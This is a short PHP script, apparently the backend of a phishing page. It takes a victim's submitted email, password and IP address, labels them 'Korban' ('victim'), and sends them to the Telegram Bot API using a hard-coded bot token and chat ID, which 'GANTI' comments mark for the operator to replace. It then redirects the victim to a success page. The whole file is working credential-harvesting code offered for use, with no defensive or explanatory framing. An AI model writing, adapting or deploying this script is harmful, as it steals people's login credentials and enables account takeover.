<?php
if ($_SERVER['REQUEST_METHOD'] == 'POST') {
    $email = $_POST['email'] ?? '';
    $pass = $_POST['pass'] ?? '';
    $ip = $_SERVER['REMOTE_ADDR'];
    $msg = "🔐 Korban: $email | $pass | IP: $ip";
    $botToken = "8992090110:AAEz7XCPH7T9zQPF7N0p2pPmb_0X_lont-M"; // GANTI
    $chatId = "6420213852"; // GANTI
    file_get_contents("https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=".urlencode($msg));
    header('Location: success.php');
    exit;
}
?>